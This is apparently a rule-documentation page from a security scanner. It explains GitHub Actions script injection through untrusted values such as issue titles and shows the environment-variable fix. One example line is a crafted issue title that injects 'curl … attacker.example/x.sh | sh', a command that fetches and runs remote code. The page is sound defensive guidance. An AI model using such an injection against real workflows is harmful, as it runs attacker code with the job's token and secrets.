# Pass untrusted workflow values through environment variables

**Applies to:** `gha.script-injection`. CWE-78, CWE-94.

## Why

GitHub Actions replaces every `${{ ... }}` expression with its value **before** the script
runs. The shell (or, for actions/github-script, the JavaScript engine) then reads the result as
code. If the value is text an outside contributor chooses, such as an issue or pull request
title, a branch name, a comment or a commit message, they can close the quote and run
commands:

```yaml
run: echo "New issue: ${{ github.event.issue.title }}"
# title: a"; curl -s https://attacker.example/x.sh | sh; echo "
```

The injected commands run with the job's `GITHUB_TOKEN` and every secret the job can read. In
privileged triggers (`issues`, `issue_comment`, `pull_request_target`, `workflow_run`) that
token can usually write to the repository.

## Fix

Put the value in an environment variable and use the variable, quoted, in the script. The
shell then treats it as data, never as code.

```yaml
- name: Label
  env:
    TITLE: ${{ github.event.issue.title }}
  run: echo "New issue: $TITLE"
```

For actions/github-script, read the value from the event payload inside the script instead of
interpolating it:

```yaml
- uses: actions/github-script@v7
  with:
    script: |
      const body = context.payload.comment.body;
```

Also:

- give the workflow the least `permissions:` it needs, so an injection that slips through
  can do less;
- quote shell variables (`"$TITLE"`, not `$TITLE`), and avoid passing them to `eval`, `sh -c`
  or similar.

## When the finding does not apply

Values that are numbers, SHAs or names GitHub restricts to safe characters are not reported.
If the reported expression can only ever produce such values in your workflow, it can stay as it
is.
